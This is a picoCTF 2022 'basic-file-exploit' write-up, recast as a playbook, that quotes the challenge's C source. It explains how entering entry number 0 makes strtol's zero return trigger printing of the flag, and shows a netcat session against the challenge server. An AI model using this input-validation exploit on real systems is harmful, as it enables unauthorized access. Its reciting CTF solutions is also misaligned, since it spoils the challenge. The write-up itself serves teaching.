# basic-file-exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-05FBD4247DA408ED`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2022/Binary_Exploitation/basic-file-exploit.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/basic-file-exploit.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/252

## Concept

Challenge link: https://learn.cylabacademy.org/library/252

## Objective

Reproduce the documented solution for basic-file-exploit and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Study the source code
- Study the source code (command 2)
- Plan of attack

## Tools

netcat, strings, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/252

**Expected:** Level: Medium
Points: 100
Tags: picoCTF 2022, Binary Exploitation
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: WILL HONG

Description:
The program provided allows you to write to a file and read what you wrote from it. 
Try playing around with it and see if you can break it!

Connect to the program with netcat:
$ nc saturn.picoctf.net 50959

The program's source code with the flag redacted can be downloaded here.
 
Hints:
1. Try passing in things the program doesn't expect. Like a string instead of a number.

### exploitation: Study the source code

The main function of the program look like this Nothing much interesting here and the program even tells us that breaking boundaries elsewhere will be helpful. Let's see were the flag is printed, that is in the data_read function If we input something which in the strtol function returns 0, we get the flag. The strtol function converts strings to long integers. A return value of zero signals a failure in the convertion but if we input the string 0 we also get a zero value so let's use that.

```c
int main(int argc, char** argv) {
  char input[3] = {'\0'};
  long command;
  int r;

  puts("Hi, welcome to my echo chamber!");
  puts("Type '1' to enter a phrase into our database");
  puts("Type '2' to echo a phrase in our database");
  puts("Type '3' to exit the program");

  while (true) {   
    r = tgetinput(input, 3);
    // Timeout on user input
    if(r == -3)
    {
      printf("Goodbye!\n");
      exit(0);
    }
    
    if ((command = strtol(input, NULL, 10)) == 0) {
      puts("Please put in a valid number");
    } else if (command == 1) {
      data_write();
      puts("Write successful, would you like to do anything else?");
    } else if (command == 2) {
      if (inputs == 0) {
        puts("No data yet");
        continue;
      }
      data_read();
      puts("Read successful, would you like to do anything else?");
    } else if (command == 3) {
      return 0;
    } else {
      puts("Please type either 1, 2 or 3");
      puts("Maybe breaking boundaries elsewhere will be helpful");
    }
  }

  return 0;
}
```

**Expected:** returns 0, we get the flag.

### exploitation: Study the source code (command 2)

The main function of the program look like this Nothing much interesting here and the program even tells us that breaking boundaries elsewhere will be helpful. Let's see were the flag is printed, that is in the data_read function If we input something which in the strtol function returns 0, we get the flag. The strtol function converts strings to long integers. A return value of zero signals a failure in the convertion but if we input the string 0 we also get a zero value so let's use that.

```c
static void data_read() {
  char entry[4];
  long entry_number;
  char output[100];
  int r;

  memset(output, '\0', 100);
  
  printf("Please enter the entry number of your data:\n");
  r = tgetinput(entry, 4);
  // Timeout on user input
  if(r == -3)
  {
    printf("Goodbye!\n");
    exit(0);
  }
  
  if ((entry_number = strtol(entry, NULL, 10)) == 0) {
    puts(flag);
    fseek(stdin, 0, SEEK_END);
    exit(0);
  }

  entry_number--;
  strncpy(output, data[entry_number], input_lengths[entry_number]);
  puts(output);
}
```

**Expected:** returns 0, we get the flag.

### exploitation: Plan of attack

We can't "reach" the data_read function directly since the program checks if there is data available as we see in this code snippet of main So we start by entering some bogus data. Then we try to read and when asked for the entry we select entry number 0.

```c
} else if (command == 2) {
      if (inputs == 0) {
        puts("No data yet");
        continue;
      }
      data_read();
      puts("Read successful, would you like to do anything else?");
```

**Expected:** we see in this code snippet of main So we start by entering some bogus data.

### flag_recovery: Connect to the server and get the flag

Finally, let's exploit and get the flag For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/picoCTF/picoCTF_2022/Binary_Exploitation/Basic_File_Exploit]
└─$ nc saturn.picoctf.net 50959
Hi, welcome to my echo chamber!
Type '1' to enter a phrase into our database
Type '2' to echo a phrase in our database
Type '3' to exit the program
1
1
Please enter your data:
picoCTF
picoCTF
Please enter the length of your data:
7
7
Your entry number is: 1
Write successful, would you like to do anything else?
2
2
Please enter the entry number of your data:
0
0
<REDACTED_FLAG>
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2022/Binary_Exploitation/basic-file-exploit.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/basic-file-exploit.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
